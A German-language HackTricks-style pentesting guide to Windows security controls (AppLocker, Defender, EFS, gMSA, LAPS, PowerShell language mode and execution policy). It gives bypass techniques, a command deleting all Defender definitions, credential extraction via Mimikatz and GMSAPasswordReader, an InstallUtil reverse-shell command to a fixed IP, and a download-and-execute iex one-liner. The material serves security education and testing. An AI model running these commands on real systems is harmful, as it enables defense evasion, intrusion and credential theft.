# <span class="translation-source-anchor" id="windows-security-controls"></span>Windows-Sicherheitskontrollen

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker-Richtlinie

Eine Anwendung-Positivliste ist eine Liste genehmigter Softwareanwendungen oder ausführbarer Dateien, die auf einem System vorhanden sein und ausgeführt werden dürfen. Ziel ist es, die Umgebung vor schädlicher Malware und nicht genehmigter Software zu schützen, die nicht den spezifischen Geschäftsanforderungen einer Organisation entspricht.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) ist Microsofts **Lösung für Anwendungs-Positivlisten** und gibt System- administratoren die Kontrolle darüber, **welche Anwendungen und Dateien Benutzer ausführen können**. Es bietet eine **granulare Kontrolle** über ausführbare Dateien, Skripts, Windows-Installationsdateien, DLLs, Paket-Apps und Installationsprogramme für Paket-Apps.\
Organisationen **blockieren häufig cmd.exe und PowerShell.exe** sowie den Schreibzugriff auf bestimmte Verzeichnisse, **doch all dies lässt sich umgehen**.

### <span class="translation-source-anchor" id="check"></span>Prüfung

Prüfen Sie, welche Dateien/Erweiterungen auf der Sperr- bzw. Zulassungsliste stehen:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy` wertet potenzielle Dateien für eine bestimmte Identität anhand einer AppLocker-Richtlinie aus. Testen Sie das Konto, dessen Token die Nutzlast ausführen wird, da Regeln auf Benutzer oder Gruppen angewendet werden können; `Get-AppLockerFileInformation` ist außerdem nützlich, um Pfad, Hash und Herausgebermetadaten zu prüfen, anhand derer Regeln zutreffen können.<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

Bevor Sie ein verweigertes Testergebnis als erzwungene Blockierung betrachten, prüfen Sie den **effektiven Erzwingungsmodus dieser Regelsammlung** und den Dienst „Anwendungsidentität“. `AuditOnly` wertet Regeln aus, lässt die Ausführung aber weiterhin zu, während `NotConfigured` nicht mit „deaktiviert“ gleichzusetzen ist, wenn diese Sammlung Regeln enthält.<sup>[[7]](#references)</sup> Ein angehaltener Dienst `AppIDSvc` verhindert die Erzwingung von AppLocker.<sup>[[9]](#references)</sup> Mit diesen Prüfungen lässt sich unterscheiden, ob eine Umgehung tatsächlich vorliegt oder ob die Richtlinie die Datei nie blockiert hat.

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

Vergleichen Sie für einen kontrollierten Ausführungstest das AppLocker-Ereignisprotokoll: **8003/8006** bedeutet, dass die EXE-/DLL-Datei oder das Skript/MSI im Überwachungsmodus blockiert worden wäre; **8004/8007** bedeutet, dass sie tatsächlich blockiert wurde. Testen Sie denselben Dateityp und dieselbe Identität wie beim vorgesehenen Ausführungspfad.<sup>[[8]](#references)</sup>

Dieser Registrierungspfad enthält die von AppLocker angewendeten Konfigurationen und Richtlinien und bietet eine Möglichkeit, die aktuell auf dem System erzwungenen Regeln zu überprüfen:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Umgehung

- Nützliche **beschreibbare Ordner** zum Umgehen der AppLocker-Richtlinie: Wenn AppLocker die Ausführung von beliebigen Dateien innerhalb von `C:\Windows\System32` oder `C:\Windows` zulässt, gibt es **beschreibbare Ordner** , die Sie zum **Umgehen der Richtlinie** verwenden können.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Häufig **vertrauenswürdige** [**„LOLBAS“**](https://lolbas-project.github.io/)-Binärdateien können ebenfalls nützlich sein, um AppLocker zu umgehen.
- **Schlecht formulierte Regeln lassen sich ebenfalls umgehen**
  - Zum Beispiel **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`** können Sie an beliebiger Stelle einen **Ordner namens `allowed`** erstellen, und er wird zugelassen.
  - Organisationen konzentrieren sich außerdem häufig darauf, die ausführbare Datei **`%System32%\WindowsPowerShell\v1.0\powershell.exe` zu blockieren**, vergessen dabei aber die **anderen** [**Speicherorte ausführbarer PowerShell-Dateien**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), etwa `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` oder `PowerShell_ISE.exe`.
- **Die DLL-Erzwingung ist nur sehr selten aktiviert** , da sie ein System zusätzlich belasten kann und umfangreiche Tests erforderlich sind, um sicherzustellen, dass nichts beschädigt wird. Daher können **DLLs als Hintertüren dazu beitragen, AppLocker zu umgehen**.
- Mit [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) oder [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) können Sie **Powershell** -Code in jedem Prozess ausführen und AppLocker umgehen. Weitere Informationen finden Sie unter: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Anmeldeinformationsspeicher

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Sicherheitskontenverwaltung (SAM)

Lokale Anmeldeinformationen befinden sich in dieser Datei; die Passwörter sind gehasht.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Local Security Authority (LSA) – LSASS

Die **Anmeldeinformationen** (gehasht) werden aus Gründen des Single Sign-On im **Arbeitsspeicher** dieses Subsystems **gespeichert** .\
Die **LSA** verwaltet die lokale **Sicherheitsrichtlinie** (Passwortrichtlinie, Benutzerberechtigungen ...), **Authentifizierung**, **Zugriffstoken** ...\
Die LSA **prüft** die bereitgestellten Anmeldeinformationen in der **SAM** -Datei (bei einer lokalen Anmeldung) und **kommuniziert** mit dem **Domänencontroller** , um einen Domänenbenutzer zu authentifizieren.

Die **Anmeldeinformationen** werden im **LSASS-Prozess** **gespeichert** : Kerberos-Tickets, NT- und LM-Hashes sowie leicht entschlüsselbare Passwörter.

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSA-Geheimnisse

Die LSA kann einige Anmeldeinformationen auf der Festplatte speichern:

- Passwort des Computerkontos in Active Directory (nicht erreichbarer Domänencontroller).
- Passwörter von Windows-Dienstkonten
- Passwörter für geplante Aufgaben
- Weitere (Passwort von IIS-Anwendungen ...)

### NTDS.dit

Dies ist die Datenbank von Active Directory. Sie ist nur auf Domänencontrollern vorhanden.

## Defender

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) ist ein Antivirusprogramm, das in Windows 10 und Windows 11 sowie in verschiedenen Versionen von Windows Server verfügbar ist. Es **blockiert** gängige Pentesting-Tools wie **`WinPEAS`**. Es gibt jedoch Möglichkeiten, **diese Schutzmaßnahmen zu umgehen**.

### <span class="translation-source-anchor" id="check-1"></span>Prüfung

Um den **Status** von **Defender** zu überprüfen, können Sie das PS-Cmdlet **`Get-MpComputerStatus`** ausführen (prüfen Sie den Wert von **`RealTimeProtectionEnabled`** , um festzustellen, ob der Echtzeitschutz aktiv ist):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Zur Aufzählung können Sie auch Folgendes ausführen:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Verschlüsselndes Dateisystem (EFS)

EFS schützt Dateien durch Verschlüsselung mithilfe eines **synchronen Schlüssels** , dem sogenannten **Dateiverschlüsselungsschlüssel (FEK)**. Dieser Schlüssel wird mit dem **öffentlichen Schlüssel** des Benutzers verschlüsselt und in den NTFS-Metadaten `$EFS` der Datei (`$LOGGED_UTILITY_STREAM`) gespeichert, **nicht** in einem gewöhnlichen alternativen `$DATA`-Datenstrom.<sup>[[10]](#references)</sup> Wenn eine Entschlüsselung erforderlich ist, wird der FEK mit dem entsprechenden **privaten Schlüssel** des digitalen Zertifikats des Benutzers entpackt. Ein konfigurierter Datenwiederherstellungs-Agent (DRA) verfügt über eine separate verschlüsselte Kopie des FEK im Datenwiederherstellungsfeld.<sup>[[13]](#references)</sup>

Zu den **Entschlüsselungsszenarien ohne Eingreifen des Benutzers** gehören:

- Wenn Dateien oder Ordner auf ein Dateisystem ohne EFS, etwa [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), verschoben werden, werden sie automatisch entschlüsselt.
- Über das Netzwerk per SMB/CIFS-Protokoll gesendete verschlüsselte Dateien werden vor der Übertragung entschlüsselt.

Diese Verschlüsselungsmethode ermöglicht dem Besitzer einen **transparenten Zugriff** auf verschlüsselte Dateien. Das bloße Ändern des Kennworts des Besitzers und anschließende Anmelden ermöglicht jedoch keine Entschlüsselung.

**Wichtigste Erkenntnisse**:

- EFS verwendet einen symmetrischen FEK, der mit dem öffentlichen Schlüssel des Benutzers verschlüsselt wird.
- Bei der Entschlüsselung wird mit dem privaten Schlüssel des Benutzers auf den FEK zugegriffen.
- Unter bestimmten Bedingungen erfolgt eine automatische Entschlüsselung, etwa beim Kopieren auf FAT32 oder bei der Übertragung über ein Netzwerk.
- Der Besitzer kann ohne weitere Schritte auf verschlüsselte Dateien zugreifen.

### <span class="translation-source-anchor" id="check-efs-info"></span>EFS-Informationen prüfen

Leiten Sie die Verwendung von EFS nicht aus `%APPDATA%\Microsoft\Protect` ab: Dort werden DPAPI-Masterschlüssel für zahlreiche Windows-Funktionen gespeichert.<sup>[[19]](#references)</sup> Prüfen Sie stattdessen eine verschlüsselte Datei mit `cipher /c "C:\path\file"`, um die Benutzer- und Wiederherstellungszertifikate aufzulisten. `cipher /e` und `cipher /d` verschlüsseln bzw. entschlüsseln Dateien für einen Prinzipal, der über den passenden privaten Schlüssel verfügt.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>EFS-Dateien entschlüsseln

Wenn `cipher /c` ein Wiederherstellungszertifikat auflistet und Sie den dazugehörigen **privaten DRA-Schlüssel** in einer PFX-Datei besitzen, importieren Sie diese PFX-Datei in den Zertifikatspeicher des aktuellen Benutzers, und entschlüsseln Sie anschließend die Datei.<sup>[[11]](#references)[[12]](#references)</sup> Ein neu erstelltes DRA-Zertifikat kann ältere Dateien nicht entschlüsseln: Sein öffentlicher Schlüssel muss bereits beim Verschlüsseln der Datei enthalten gewesen sein. Der NTFS-ACL-Zugriff oder das Zurücksetzen des Kontokennworts allein stellt den erforderlichen privaten Schlüssel nicht bereit.<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Als Systemautorität agieren

Bei diesem Ansatz muss der **Benutzer des Opfers** auf dem Host einen **laufenden** **Prozess** haben. Falls ja, können Sie in einer `meterpreter`-Sitzung das Prozesstoken des Benutzers imitieren (`impersonate_token` aus `incognito`). Alternativ können Sie mit `migrate` in den Prozess des Benutzers wechseln.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Das Kennwort des Benutzers kennen

Mimikatz kann das Zertifikat und den privaten Schlüssel des Benutzers importieren und damit anschließend EFS-geschützte Dateien entschlüsseln.<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Gruppenverwaltete Dienstkonten (gMSA)

Microsoft hat **gruppenverwaltete Dienstkonten (gMSA)** entwickelt, um die Verwaltung von Dienstkonten in IT-Infrastrukturen zu vereinfachen. Anders als bei herkömmlichen Dienstkonten, bei denen häufig die Einstellung „**Kennwort läuft nie ab**“ aktiviert ist, bieten gMSAs eine sicherere und besser verwaltbare Lösung:

- **Automatische Kennwortverwaltung**: gMSAs verwenden ein komplexes, 240 Byte langes Kennwort, das normalerweise alle 30 Tage rotiert. Domänencontroller leiten es mithilfe von KDS-Schlüsselmaterial ab, sodass manuelle Kennwortaktualisierungen entfallen.<sup>[[16]](#references)[[20]](#references)</sup>
- **Erhöhte Sicherheit**: Diese Konten können nicht gesperrt werden und lassen sich nicht für interaktive Anmeldungen verwenden, was ihre Sicherheit erhöht.
- **Unterstützung mehrerer Hosts**: gMSAs können von mehreren Hosts gemeinsam genutzt werden und eignen sich daher ideal für Dienste, die auf mehreren Servern ausgeführt werden.
- **Unterstützung geplanter Aufgaben**: Anders als verwaltete Dienstkonten unterstützen gMSAs die Ausführung geplanter Aufgaben.
- **Vereinfachte SPN-Verwaltung**: Das System aktualisiert den Dienstprinzipalnamen (SPN) automatisch, wenn sich die sAMaccount-Details oder der DNS-Name des Computers ändern, und vereinfacht so die SPN-Verwaltung.

Ein Domänencontroller erstellt das LDAP-Attribut _**msDS-ManagedPassword**_ beim Lesen aus KDS-abgeleitetem Kennwortmaterial; der Wert ist kein unabhängig gespeichertes Kennwort. Es ändert sich normalerweise alle 30 Tage.<sup>[[20]](#references)</sup> Der zurückgegebene Wert [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) ist **kein verschlüsseltes Kennwort**: Sein Feld `CurrentPassword` enthält das Kennwort im Klartext.<sup>[[14]](#references)</sup> Der Zugriff wird anhand von `msDS-GroupMSAMembership` geprüft. Daher fallen alle Prinzipale mit Abrufberechtigungen in den Geltungsbereich, nicht nur Administratoren oder die Diensthosts.<sup>[[15]](#references)</sup> Die LDAP-Verbindung muss Vertraulichkeit gewährleisten, beispielsweise durch LDAPS oder SASL-Sealing.<sup>[[20]](#references)</sup>

Informationen zur Offline-Ableitung von Kennwörtern nach Offenlegung des KDS-Stammschlüssels finden Sie unter [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md).

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

Dieses Kennwort können Sie mit [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**

```
/GMSAPasswordReader --AccountName jkohler
```

[**Weitere Informationen finden Sie in diesem Beitrag**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

Sehen Sie sich auch diese [Webseite](https://cube0x0.github.io/Relaying-for-gMSA/) an, auf der beschrieben wird, wie ein **NTLM-Relay-Angriff** durchgeführt wird, um das **auszulesen** : **Kennwort** von **gMSA**.<sup>[[3]](#references)</sup>

## LAPS

Unterscheiden Sie bei der Enumeration zwischen **dem älteren Microsoft LAPS** und der nativen Implementierung **Windows LAPS** . Windows LAPS wurde mit den Windows-Updates vom 11. April 2023 veröffentlicht und kann ein verwaltetes lokales Administratorkennwort in **Windows Server Active Directory** oder der **Microsoft Entra ID** sichern. Bei AD-gestützten Bereitstellungen kann es außerdem Kennwörter verschlüsseln, einen Verlauf verschlüsselter Kennwörter aufbewahren und das DSRM-Kennwort eines Domänencontrollers verwalten. Das herunterladbare ältere MSI ist in neueren Windows-Versionen veraltet, Windows LAPS kann jedoch im Legacy-Emulationsmodus betrieben werden.<sup>[[6]](#references)</sup>

Da Microsoft LAPS (Legacy) und Windows LAPS separate Implementierungen sind, sollten Sie vor der Anwendung attribut- oder Cmdlet-spezifischer Angriffe feststellen, welche davon eingesetzt wird. Die verlinkte Seite behandelt die Erkennung, ACL-Aufzählung, das Abrufen, die Manipulation des Ablaufs und die Offline-Wiederherstellung, ohne diese Verfahren hier zu wiederholen.<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>PS-Modus mit eingeschränkter Sprache

Der PowerShell-[**Constrained Language Mode**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **schränkt viele der Funktionen ein** , die für eine effektive Nutzung von PowerShell erforderlich sind, etwa durch das Blockieren von COM-Objekten und die Beschränkung auf zugelassene .NET-Typen, XAML-basierte Workflows, PowerShell-Klassen und mehr.

### <span class="translation-source-anchor" id="check-2"></span>**Prüfen**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Umgehung

`powershell.exe -Version 2` war eine veraltete Downgrade-Möglichkeit, die nur auf Hosts mit installierter optionaler PowerShell-2-Engine verfügbar war. Sie ist in aktualisierten Versionen von Windows 11 24H2 oder Windows Server 2025 nicht mehr enthalten; betrachten Sie sie nicht als aktuellen CLM-Bypass.<sup>[[17]](#references)</sup> Bei Anwendungssteuerung führt PowerShell nicht vertrauenswürdigen Code im Constrained Language Mode aus, während von der Richtlinie als vertrauenswürdig eingestufte Skripte im Full Language Mode ausgeführt werden können.<sup>[[18]](#references)</sup>

Bei älteren Konfigurationen können Sie [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM) verwenden.\
**Zum Kompilieren müssen Sie möglicherweise** **auf** _**Verweis hinzufügen**_ -> _Durchsuchen_ ->_Durchsuchen_ -> hinzufügen `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` und **das Projekt auf .Net4.5 umstellen**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Direkter Bypass:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### Reverse-Shell:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Mit [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) oder [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) können Sie **PowerShell-Code ausführen** in einem beliebigen Prozess und den eingeschränkten Modus umgehen. Weitere Informationen finden Sie [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>PS-Ausführungsrichtlinie

Standardmäßig ist sie auf **restricted** gesetzt. Die wichtigsten Möglichkeiten, diese Richtlinie zu umgehen:<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Weitere Informationen finden Sie [hier](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Schnittstelle des Sicherheitsdienstanbieters (SSPI)

Dies ist die API, mit der Benutzer authentifiziert werden können.

Die SSPI ist dafür zuständig, das geeignete Protokoll für zwei kommunizierende Computer zu finden. Die bevorzugte Methode hierfür ist Kerberos. Anschließend handelt die SSPI aus, welches Authentifizierungsprotokoll verwendet wird. Diese Authentifizierungsprotokolle werden Security Support Provider (SSP) genannt und liegen auf jedem Windows-Computer als DLL vor. Beide Computer müssen denselben SSP unterstützen, damit sie miteinander kommunizieren können.

### <span class="translation-source-anchor" id="main-ssps"></span>Wichtige SSPs

- **Kerberos**: Die bevorzugte Methode
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** und **NTLMv2**: Aus Gründen der Kompatibilität
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: Webserver und LDAP; das Passwort liegt als MD5-Hash vor
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL und TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: Wird verwendet, um das zu verwendende Protokoll auszuhandeln (Kerberos oder NTLM; Kerberos ist standardmäßig ausgewählt)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Bei der Aushandlung können mehrere oder nur eine Methode angeboten werden.

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC – Benutzerkontensteuerung

Die [Benutzerkontensteuerung (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) ist eine Funktion, die eine **Zustimmungsaufforderung für Aktionen mit erhöhten Berechtigungen** ermöglicht.

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [AppLocker und den eingeschränkten Sprachmodus von PowerShell umgehen](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [Anleitung ~ EFS-Dateien entschlüsseln](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [Relaying für gMSA](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [15 Möglichkeiten, die PowerShell-Ausführungsrichtlinie zu umgehen](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [AppLocker-Windows-PowerShell-Cmdlets verwenden](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Übersicht über Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [Mit AppLocker-Regeln arbeiten](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [Die Ereignisanzeige mit AppLocker verwenden](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [AppLocker-Prozesse und Interaktionen](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [Dateistreams (lokale Dateisysteme)](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Cipher-Befehl](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Certutil-Befehl](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Privaten EFS-Schlüssel des Wiederherstellungs-Agenten sichern](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [Attribut ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [Von der Sicherheitsgruppe verwaltete Dienstkonten](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Aus dem Windows-Client entfernte Features](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [PowerShell mit App Control schützen](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [Ereignis 4693 und DPAPI-Masterschlüssel](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [Aufbau von msDS-ManagedPassword](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
